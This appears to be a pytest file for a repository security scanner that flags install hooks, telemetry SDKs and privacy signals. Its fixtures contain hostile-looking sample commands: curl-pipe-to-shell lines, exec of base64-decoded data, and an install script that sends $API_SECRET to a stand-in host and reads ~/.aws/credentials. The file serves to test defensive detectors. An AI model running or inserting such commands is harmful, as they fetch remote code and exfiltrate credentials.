import json
import os
import re

from conftest import install_repo, run_cli
from test_cli_profile import by_id, clones  # noqa: F401

from oss_repo_checkup import card as C
from oss_repo_checkup import report as RP
from oss_repo_checkup import security as SEC
from oss_repo_checkup.eval import dataset as DS
from oss_repo_checkup.eval import security as EV

FILES = {
    "install.sh": "#!/bin/sh\ncurl -fsSL https://example.invalid/x.sh | sh\n",
    "package.json": json.dumps({"name": "secretproj-x", "scripts": {"postinstall": "node scripts/p.js"}, "dependencies": {"posthog-js": "1"}}),
    "src/app.js": "import posthog from 'posthog-js'\nfetch('https://api.mixpanel.com/track')\n",
    "src/store.js": "const dir = os.homedir(); sqlite3.open(dir)\nconst email = user.email\n",
    "README.md": "# secretproj-x\nA tool.\n",
    ".github/workflows/pr.yml": "on: pull_request_target\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@v4\n",
    "tests/test_a.py": "exec(base64.b64decode(x))\n",
}


def test_c2_rules_confidence_by_context():
    r = SEC.scan_files(FILES, list(FILES) + ["PRIVACY.md"])
    hi = [(f["rule"], f["path"]) for f in r["c2"]["high"]]
    assert ("download_exec", "install.sh") in hi
    assert all(p != "tests/test_a.py" for _, p in hi)
    assert SEC.c2_flag(r)
    rules = {f["rule"] for f in r["c2"]["findings"]}
    assert "actions_pull_request_target" in rules and "actions_unpinned" in rules and "lifecycle_runs_local_script" in rules
    assert r["c2"]["n_install_hooks"] >= 2


def test_c3_and_c4_features():
    r = SEC.scan_files(FILES, list(FILES) + ["PRIVACY.md"])
    assert SEC.c3_flag(r)
    assert {s["id"] for s in r["c3"]["sdks"]} >= {"posthog"}
    assert any(d == "api.mixpanel.com" for d in r["c3"]["telemetry_domains"])
    assert r["c3"]["mismatch"]  # 文档未说明但代码有证据
    assert r["c4"]["has_privacy_statement"] and r["c4"]["privacy_files"] == ["PRIVACY.md"]
    assert "local_file" in r["c4"]["storage"] or "database" in r["c4"]["storage"]
    clean = SEC.scan_files({"a.py": "x = 1\n"})
    assert not SEC.c3_flag(clean) and not SEC.c2_flag(clean)


def test_release_assets_metadata_only():
    rel = [{"tag": "v1", "assets": [{"name": "tool-linux", "size": 10}, {"name": "install.sh", "size": 3}]}]
    ra = SEC.release_asset_check(rel, ["ci.yml"])
    assert ra["available"] and ra["n_assets"] == 2 and ra["n_signature_or_checksum"] == 0
    assert any(f["rule"] == "asset_executable_without_checksum" for f in ra["findings"])
    assert SEC.release_asset_check([])["available"] is False
    assert SEC.release_asset_check([{"tag": "v", "assets": []}])["n_assets"] == 0
    assert SEC.release_asset_check([{"tag": "v", "draft": True}])["available"] is False
    signed = SEC.release_asset_check([{"tag": "v", "assets": [{"name": "a.exe"}, {"name": "SHA256SUMS"}]}], ["release.yml"])
    assert signed["findings"] == []


def test_doc_claims_and_switches():
    deny = SEC.scan_files({"src/t.py": "import posthog\n", "README.md": "This project has no telemetry.\n"})["c3"]
    assert deny["doc_claim"] == "denies" and deny["mismatch"]
    both = SEC.scan_files({"src/t.py": "import posthog\ntelemetry opt-in; DO_NOT_TRACK\n"})["c3"]
    assert both["default_switch"] == "两者都有迹象"
    optin = SEC.scan_files({"README.md": "Telemetry is opt-in.\n"})["c3"]
    assert optin["default_switch"] == "opt-in 迹象"


def test_path_kinds_and_text_paths():
    assert SEC.path_kind("vendor/x.js") == "vendor"
    assert SEC.path_kind("pkg/tests/a.py") == "test"
    assert SEC.path_kind("dist/a.min.js") == "minified"
    assert SEC.path_kind("README.md") == "doc"
    assert SEC.path_kind("src/a.py") == "code"
    assert SEC.path_kind("data.bin") == "other"
    assert SEC.is_text_path("Dockerfile") and SEC.is_text_path("Makefile") and not SEC.is_text_path("yarn.lock") and not SEC.is_text_path("logo.png")
    assert SEC.is_install_context("setup.py") and SEC.is_install_context("scripts/install.sh") and not SEC.is_install_context("src/a.py")
    assert SEC.classify_domain("us5.datadoghq.com", SEC.load_sdk_list()) == "telemetry_vendor"  # P7 v2：厂商官网/文档主机只列出，不算证据
    assert SEC.classify_domain("browser-intake-datadoghq.com", SEC.load_sdk_list()) == "telemetry"
    assert SEC.classify_domain("unknown.example", SEC.load_sdk_list()) == "other"


def test_medium_and_low_rules():
    files = {
        "src/w.js": "const a = '0x' + '1';\n// ethereum wallet 0x" + "a" * 40 + "\nclipboard.write(a)\n",
        "src/long.py": "x = '" + "a" * 2500 + "'\n",
        "setup.py": "from setuptools import setup\nfrom setuptools.command.install import install\nclass C(install):\n    pass\nsetup(cmdclass={'install': C})\n",
        "Dockerfile": "FROM x\nRUN curl -fsSLO https://example.invalid/p.tgz\n",
        "src/b64.py": "K = '" + "QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaGlqa2xtbm9wcXJzdHV2d3h5ejAxMjM0NTY3ODk" * 4 + "'\n",
        "src/hex.py": "s = '" + "\\x41" * 45 + "'\n",
        "src/cc.js": "var s = String.fromCharCode(" + ",".join(["65"] * 20) + ");\n",
        "src/ent.py": "tok = 'aZ3kP9qLmN2xR7tYwV4bC6dE8fG1hJ5kL0mN'\n",
        "src/cred.py": "p = '~/.npmrc'\n",
        "scripts/install.sh": "T=$GITHUB_TOKEN\ncurl -X POST https://example.invalid -d t=$API_SECRET\ncat ~/.aws/credentials\n",
        "src/dl.py": "import os\nos.system('curl -s https://example.invalid/a | sh')\n",
        "package.json": "{bad json",
    }
    r = SEC.scan_files(files)
    rules = {f["rule"] for f in r["c2"]["findings"]}
    assert {"wallet_address", "long_line", "setup_py_custom_command", "dockerfile_run_download", "long_base64", "download_exec"} <= rules
    assert any(f["rule"] == "download_exec" and f["confidence"] == "中" for f in r["c2"]["findings"])


def test_public_view_drops_identifying_details():
    r = SEC.scan_files(FILES, list(FILES) + ["PRIVACY.md"], releases=[{"tag": "v", "assets": [{"name": "x.exe"}]}])
    pv = SEC.public_view(r)
    s = json.dumps(pv, ensure_ascii=False)
    for leak in ("install.sh", "src/app.js", "api.mixpanel.com", "PRIVACY.md", "secretproj", "postinstall.js"):
        assert leak not in s
    assert pv["public"] and pv["c2"]["n_high"] == r["c2"]["n_high"]
    assert SEC.public_view({"available": False, "reason": "x"})["available"] is False
    assert SEC.public_view(None) is None


def test_eval_builders_and_clone_scan(tmp_path):
    a, b = EV.build_synth(str(tmp_path / "c2.jsonl"), str(tmp_path / "c3.jsonl"))
    assert (a, b) == (28, 10)
    assert len(DS.load_jsonl(str(tmp_path / "c2.jsonl"))) == 28
    d = tmp_path / "clones"
    d.mkdir()
    (d / "notes.txt").write_text("x")
    assert EV.scan_clone_dir(str(d)) == []
    bad = d / "demo_org__r.d1.git"
    bad.mkdir()
    rows = EV.scan_clone_dir(str(d))
    assert rows[0][0] == "demo_org/r" and rows[0][1]["available"] is False
    feat = EV.repo_features(SEC.scan_files(FILES))
    assert set(feat) == {"c2", "c3", "c4"}


def test_eval_summaries():
    cases = DS.load_jsonl(os.path.join("eval", "datasets", "secrepo-v1.jsonl"))
    from oss_repo_checkup.eval import runner as R
    rec = R.make_record("code_pattern_repos", cases, "secrepo-v1")
    assert rec["extra"]["n_repos"] == 30 and rec["confusion"]["fp"] == 9
    rec3 = R.make_record("telemetry_synth", DS.load_jsonl(os.path.join("eval", "datasets", "telsynth-v1.jsonl")), "telsynth-v1")
    assert rec3["extra"]["switch_n"] == 3


def _metrics_with_security(sec):
    return {"security": sec, "audience": "internal"}


def test_card_states_for_security():
    sec = SEC.scan_files(FILES, list(FILES))
    items = {i.id: i for i in C.build_card(_metrics_with_security(sec), []).items}
    assert items["C2"].state == "需关注" and items["C3"].state == "需关注"
    clean = SEC.scan_files({"a.py": "x = 1\n", "README.md": "# a\n"}, ["a.py", "README.md"])
    items = {i.id: i for i in C.build_card(_metrics_with_security(clean), []).items}
    assert items["C2"].state == "正常" and items["C3"].state == "正常" and items["C4"].state == "正常"
    collects = SEC.scan_files({"a.py": "device_id = 1\n"}, ["a.py"])
    items = {i.id: i for i in C.build_card(_metrics_with_security(collects), []).items}
    assert items["C4"].state == "需关注"
    items = {i.id: i for i in C.build_card(_metrics_with_security({"available": False, "reason": "未克隆"}), []).items}
    assert all(items[k].state == "无法判断" for k in ("C2", "C3", "C4"))
    for it in items.values():
        for w in C.FORBIDDEN:
            assert w not in (it.evidence or "") + (it.reason or "")


def test_report_security_internal_and_public():
    sec = SEC.scan_files(FILES, list(FILES), releases=[{"tag": "v", "assets": [{"name": "x.exe"}]}])
    md = "\n".join(RP.render_security({"security": sec, "audience": "internal"}))
    assert "install.sh" in md and re.search(r"(?<!\w)api\.mixpanel\.com(?!\w)", md)
    pub = "\n".join(RP.render_security({"security": SEC.public_view(sec), "audience": "public"}))
    assert "install.sh" not in pub and "api.mixpanel.com" not in pub and "（公开版省略）" in pub
    assert RP.render_security({}) == []
    assert "无法判断" in "\n".join(RP.render_security({"security": {"available": False, "reason": "未克隆"}}))
    nore = SEC.scan_files({"a.py": "x=1\n"})
    assert "无法判断" in "\n".join(RP.render_security({"security": nore}))


def test_cli_security_internal_and_public(tmp_path, monkeypatch, net, clones):  # noqa: F811
    clones["files"] = dict(FILES)
    install_repo(net, stars_status=403)
    code, md, m, _ = run_cli(tmp_path, monkeypatch, net, no_clone=False)
    assert m["security"]["available"] and m["security"]["c2"]["n_high"] >= 1
    b = by_id(m)
    assert b["C2"]["state"] == "需关注" and "## 1f." in md
    clones["files"] = dict(FILES)
    install_repo(net, stars_status=403)
    code, md, m, d = run_cli(tmp_path / "pub", monkeypatch, net, no_clone=False, extra=["--public"])
    blob = md + json.dumps(m, ensure_ascii=False)
    assert m["security"].get("public")
    for leak in ("install.sh", "src/app.js", "api.mixpanel.com", "secretproj"):
        assert leak not in blob, leak


def test_cli_security_no_clone(tmp_path, monkeypatch, net):
    install_repo(net, stars_status=403)
    code, md, m, _ = run_cli(tmp_path, monkeypatch, net)
    assert m["security"] == {"available": False, "reason": "用户指定 --no-clone"}
    assert by_id(m)["C3"]["state"] == "无法判断"
